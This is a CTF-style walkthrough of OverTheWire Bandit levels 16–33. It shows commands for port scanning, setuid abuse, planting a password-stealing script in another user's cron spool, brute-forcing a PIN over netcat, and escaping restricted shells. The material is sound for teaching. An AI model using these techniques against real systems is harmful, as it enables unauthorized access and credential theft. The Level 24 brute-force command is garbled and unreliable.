# OverTheWire: Bandit Wargame Walkthrough (Levels 16–33)

A step-by-step reference of the port scanning, privilege escalation, `cron` exploitation, restricted-shell escapes, and Git forensics techniques I learned while completing **Bandit Levels 16 through 33**.

> **Note:** In accordance with OverTheWire's fair-play rules, all actual level passwords and private SSH keys have been omitted from this repository.

---

## Level 16 → Level 17: Port Scanning (`nmap`) & SSL/TLS Services
* **Goal:** Scan `localhost` ports `31000`–`32000`, identify which open port speaks SSL/TLS, and submit the `bandit16` password over SSL to receive an RSA private key for `bandit17`.
* **Commands:**
  ```bash
  nmap -sV -p 31000-32000 localhost
  cat /etc/bandit_pass/bandit16 | openssl s_client -connect localhost:<SSL_PORT> -quiet
  ```
* **Key Takeaways:**
  * `nmap -sV` probes open ports for service versions and flags TLS-wrapped ports as `ssl/unknown`.
  * Piping the password (or passing `-quiet` to `openssl s_client`) prevents capital `K` or `R` characters in passwords from triggering TLS `KEYUPDATE` or renegotiation controls.

---

## Level 17 → Level 18: Comparing Files (`diff`)
* **Goal:** Find the single modified password line between `passwords.old` and `passwords.new`.
* **Command:**
  ```bash
  diff passwords.old passwords.new
  ```
* **Key Takeaway:** `diff` compares files line-by-line, marking lines from the first file with `<` and updated lines from the second file with `>`.

---

## Level 18 → Level 19: Bypassing `.bashrc` Traps via Remote SSH Execution
* **Goal:** Read `readme` on `bandit18` without getting disconnected by a modified `.bashrc` (`Byebye !`).
* **Command:**
  ```bash
  ssh bandit18@bandit.labs.overthewire.org -p 2220 "cat readme"
  ```
* **Key Takeaway:** Passing a command directly at the end of `ssh` executes it non-interactively, skipping `.bashrc` startup scripts.

---

## Level 19 → Level 20: `setuid` Binaries (`-rwsr-x---`)
* **Goal:** Use the `bandit20-do` `setuid` binary to read `/etc/bandit_pass/bandit20`.
* **Command:**
  ```bash
  ./bandit20-do cat /etc/bandit_pass/bandit20
  ```
* **Key Takeaway:** Files with the `setuid` bit (`s` in the owner execute slot) execute with the privileges of the file's owner (`bandit20`) rather than the caller (`bandit19`).

---

## Level 20 → Level 21: Local Netcat Listeners (`nc -l`) & Background Jobs (`&`)
* **Goal:** Open a local listening port serving the `bandit20` password so `./suconnect` verifies it and returns the `bandit21` password.
* **Commands:**
  ```bash
  cat /etc/bandit_pass/bandit20 | nc -l -p 4444 &
  ./suconnect 4444
  ```
* **Key Takeaways:**
  * `nc -l -p <port>` turns Netcat into a listening TCP server.
  * Appending `&` runs the listener in the background so `./suconnect` can be executed in the same terminal.

---

## Level 21 → Level 22: Inspecting Scheduled `cron` Jobs
* **Goal:** Read `/etc/cron.d/cronjob_bandit22` and its target script to locate where `bandit22`'s password is copied.
* **Commands:**
  ```bash
  cat /etc/cron.d/cronjob_bandit22
  cat /usr/bin/cronjob_bandit22.sh
  cat /tmp/<target_filename>
  ```
* **Key Takeaway:** System-wide scheduled tasks live in `/etc/cron.d/`, where `* * * * *` schedules a command to execute every minute under the specified user account.

---

## Level 22 → Level 23: Dynamic Filenames & MD5 Hashing (`md5sum`)
* **Goal:** Compute the MD5-hashed filename generated when `cronjob_bandit23.sh` runs as `bandit23`.
* **Commands:**
  ```bash
  echo I am user bandit23 | md5sum | cut -d ' ' -f 1
  cat /tmp/<32_char_md5_hash>
  ```
* **Key Takeaway:** Understanding `$(whoami)` command substitution and `md5sum` lets you reproduce dynamic file paths created by another user's `cron` script.

---

## Level 23 → Level 24: Arbitrary Script Execution via `cron` Spool
* **Goal:** Place an executable Bash script into `/var/spool/bandit24/foo/` so `bandit24`'s `cron` job executes it and writes `/etc/bandit_pass/bandit24` to `/tmp`.
* **Commands:**
  ```bash
  mkdir /tmp/temp23 && chmod 777 /tmp/temp23
  cat << 'EOF' > /tmp/temp23/steal.sh
  #!/bin/bash
  cat /etc/bandit_pass/bandit24 > /tmp/temp23/pass.txt
  EOF
  chmod 777 /tmp/temp23/steal.sh
  cp /tmp/temp23/steal.sh /var/spool/bandit24/foo/
  sleep 60 && cat /tmp/temp23/pass.txt
  ```
* **Key Takeaway:** Both the payload script and the output folder in `/tmp` must grant write/execute permissions (`777`) so the target user (`bandit24`) can execute the script and write the output file.

---

## Level 24 → Level 25: Brute-Forcing a 4-Digit PIN via Bash `for` Loop
* **Goal:** Stream all 10,000 four-digit PINs (`0000`–`9999`) alongside the `bandit24` password into port `30002` over a single `nc` connection.
* **Command:**
  ```bash
  for i in {0000..9999}; do echo "\((cat /etc/bandit_pass/bandit24)\)i"; done | nc localhost 30002 | grep -v "Wrong!"
  ```
* **Key Takeaways:**
  * Zero-padded brace expansion (`{0000..9999}`) preserves leading zeros (`0007`).
  * `grep -v` inverts matching to filter out failed attempts.

---

## Level 25 → Level 26 → Level 27: Restricted Shell Escape (`more` → `vim` → `:shell`)
* **Goal:** Break out of `bandit26`'s restricted `showtext` login shell and use `./bandit27-do` to retrieve `bandit27`'s password.
* **Commands:**
  ```bash
  # Shrink local terminal window to 3–5 lines tall first, then connect:
  ssh -i bandit26.key bandit26@bandit.labs.overthewire.org -p 2220
  # Inside paused `more` prompt: press `v` to open vim, then run:
  :set shell=/bin/bash
  :shell
  cat /etc/bandit_pass/bandit26
  ./bandit27-do cat /etc/bandit_pass/bandit27
  ```
* **Key Takeaway:** Shrinking the terminal forces `more` to paginate (`--More--`), allowing `v` to launch `vim` and spawn an unrestricted Bash shell.

---

## Level 27 → Level 28: Cloning a Remote Git Repository over SSH
* **Goal:** Clone `bandit27-git`'s repository onto a local machine over custom SSH port `2220` and read `README`.
* **Commands:**
  ```bash
  git clone ssh://bandit27-git@bandit.labs.overthewire.org:2220/home/bandit27-git/repo
  cd repo && cat README
  ```
* **Key Takeaway:** `git clone` specifies non-standard SSH ports directly in the `ssh://user@host:port/path` URL rather than using `-p`.

---

## Level 28 → Level 29: Recovering Redacted Secrets from Git History (`git log -p`)
* **Goal:** Recover the password removed from `README.md` in an earlier commit.
* **Commands:**
  ```bash
  git clone ssh://bandit28-git@bandit.labs.overthewire.org:2220/home/bandit28-git/repo
  cd repo && git log -p
  ```
* **Key Takeaway:** Overwriting a secret in a new commit does not remove it from `.git` history; `git log -p` reveals full patch diffs across prior commits.

---

## Level 29 → Level 30: Inspecting Remote Git Branches (`git branch -a`)
* **Goal:** Switch from `master` to the remote `dev` branch to locate the password omitted from production.
* **Commands:**
  ```bash
  git clone ssh://bandit29-git@bandit.labs.overthewire.org:2220/home/bandit29-git/repo
  cd repo
  git branch -a
  git checkout dev
  cat README.md
  ```
* **Key Takeaway:** `git branch -a` exposes remote-tracking branches (`remotes/origin/dev`) that are not checked out by default upon cloning.

---

## Level 30 → Level 31: Inspecting Git Tags (`git tag` & `git show`)
* **Goal:** Find the hidden `secret` tag and inspect its contents.
* **Commands:**
  ```bash
  git clone ssh://bandit30-git@bandit.labs.overthewire.org:2220/home/bandit30-git/repo
  cd repo
  git tag
  git show secret
  ```
* **Key Takeaway:** Git tags can point to standalone annotated objects outside standard branch histories.

---

## Level 31 → Level 32: Bypassing `.gitignore` (`git add -f`) & Pushing to Trigger Hooks
* **Goal:** Force-stage an ignored `key.txt` file containing `May I come in?` and push it to `master` to trigger the remote server's validation hook.
* **Commands:**
  ```bash
  git clone ssh://bandit31-git@bandit.labs.overthewire.org:2220/home/bandit31-git/repo
  cd repo
  echo "May I come in?" > key.txt
  git add -f key.txt
  git commit -m "Add key.txt"
  git push origin HEAD:master
  ```
* **Key Takeaway:** `git add -f` overrides `.gitignore` rules, and pushing to `HEAD:master` ensures detached-`HEAD` commits land directly on the remote `master` branch.

---

## Level 32 → Level 33: Escaping the `UPPERCASE` Shell (`$0`)
* **Goal:** Break out of `bandit32`'s uppercase-converting shell and read the final `bandit33` password.
* **Commands:**
  ```bash
  ssh bandit32@bandit.labs.overthewire.org -p 2220
  \$0
  cat /etc/bandit_pass/bandit33
  ```
* **Key Takeaway:** Special shell parameter `$0` expands to the current shell binary (`sh`) without using alphabetic letters, spawning a standard lowercase shell.
